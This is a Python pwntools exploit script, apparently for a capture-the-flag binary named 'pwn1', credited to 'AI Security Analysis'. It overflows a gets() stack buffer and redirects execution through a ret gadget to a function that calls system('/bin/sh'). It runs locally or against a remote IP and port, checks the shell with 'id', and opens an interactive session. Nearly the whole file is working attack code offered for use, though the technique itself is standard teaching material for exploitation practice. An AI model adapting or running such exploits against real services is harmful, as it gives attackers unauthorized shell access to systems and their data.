#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
================================================================================
pwn1 - Stack Buffer Overflow Exploit (AI-Enhanced Version)
================================================================================

Target Binary: pwn1 (64-bit ELF, x86-64)
Vulnerability Type: Stack Buffer Overflow
Architecture: x86-64 (64-bit Linux)

Binary Protections:
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled (but has RWX segments)
    PIE:        No PIE (0x400000)

Vulnerability Analysis:
    The main() function uses gets() to read user input into a 0xf-byte stack
    buffer without any bounds checking. This allows an attacker to overflow
    the buffer and overwrite the return address.

    The binary contains a fun() function at 0x401186 that calls system("/bin/sh"),
    providing a direct path to a shell.

Exploitation Strategy:
    1. Send 0x17 bytes of padding (0xf buffer + 8 bytes saved rbp)
    2. Add a ret gadget for stack alignment (required for system() on x86-64)
    3. Overwrite return address with fun() @ 0x401186
    4. When main() returns, it jumps to fun() -> system("/bin/sh")

Memory Layout:
    [buffer 0xf bytes] [saved rbp 8 bytes] [ret gadget] [fun() address]

Important Note:
    On x86-64 Linux, system() requires 16-byte stack alignment. Adding a
    ret gadget before calling fun() ensures proper alignment.

Author: AI Security Analysis
Date: 2026-05-10
================================================================================
"""

from pwn import *
import argparse

# Context setup for 64-bit x86
context.arch = 'amd64'
context.os = 'linux'
context.log_level = 'info'

# Configuration
BINARY_PATH = './pwn1'


class Pwn1Exploit:
    """Exploit class for pwn1 stack overflow vulnerability"""

    def __init__(self, target=None, port=None, debug=False):
        """
        Initialize exploit

        Args:
            target: Remote host IP (None for local)
            port: Remote port (None for local)
            debug: Enable GDB debugging
        """
        self.target = target
        self.port = port
        self.debug = debug
        self.io = None

    def connect(self):
        """Establish connection to target"""
        if self.target and self.port:
            self.io = remote(self.target, self.port)
            log.info(f"Connected to {self.target}:{self.port}")
        else:
            self.io = process(BINARY_PATH)
            log.info("Started local process")

            if self.debug:
                gdb.attach(self.io, '''
                    b *0x401186
                    c
                ''')

    def exploit(self):
        """
        Execute the stack overflow exploit

        The main() function has a stack buffer of 0xf bytes.
        gets() reads unlimited input, allowing us to overflow.

        Stack layout:
        - buffer: 0xf bytes
        - saved rbp: 8 bytes
        - return address: 8 bytes

        Total padding needed: 0xf + 8 = 0x17 bytes

        Important: Need ret gadget for stack alignment before calling fun()
        """
        log.info("=" * 60)
        log.info("Starting Stack Buffer Overflow Exploit")
        log.info("=" * 60)

        # Key addresses
        ret_gadget = 0x401185  # ret instruction for stack alignment
        fun_addr = 0x401186   # fun() calls system("/bin/sh")

        log.info(f"Ret gadget: {hex(ret_gadget)}")
        log.info(f"Target function: fun() @ {hex(fun_addr)}")

        # Construct payload
        # 0x17 bytes padding + ret gadget (alignment) + fun address
        padding = b'A' * 0x17
        payload = padding + p64(ret_gadget) + p64(fun_addr)

        log.info(f"Payload size: {len(payload)} bytes")
        log.info(f"Offset to return address: 0x17 (23 bytes)")

        # Wait for prompt
        self.io.recv()

        # Send payload
        log.info("Sending payload...")
        self.io.sendline(payload)

        log.success("Payload sent! Shell should be spawning...")

        # Give the shell time to start
        import time
        time.sleep(0.3)

        # Test the shell
        self.io.sendline(b'id')
        time.sleep(0.2)

        try:
            output = self.io.recv(timeout=2)
            log.success(f"Shell output: {output.decode(errors='ignore').strip()}")
        except:
            pass

        return self.io

    def interactive(self):
        """Enter interactive mode"""
        self.io.interactive()


def main():
    """Main entry point"""
    parser = argparse.ArgumentParser(
        description='pwn1 Stack Overflow Exploit',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
    Local exploitation:
        python3 exp.py

    Remote exploitation:
        python3 exp.py -t 192.168.1.1 -p 9999

    Debug mode:
        python3 exp.py -d
        """
    )
    parser.add_argument('-t', '--target', help='Remote target IP')
    parser.add_argument('-p', '--port', type=int, help='Remote target port')
    parser.add_argument('-d', '--debug', action='store_true',
                        help='Enable GDB debugging')

    args = parser.parse_args()

    # Create and run exploit
    exploit = Pwn1Exploit(
        target=args.target,
        port=args.port,
        debug=args.debug
    )

    try:
        exploit.connect()
        exploit.exploit()
        exploit.interactive()

    except KeyboardInterrupt:
        log.info("Exploit interrupted by user")
    except Exception as e:
        log.error(f"Exploit failed: {e}")
        raise


if __name__ == "__main__":
    main()
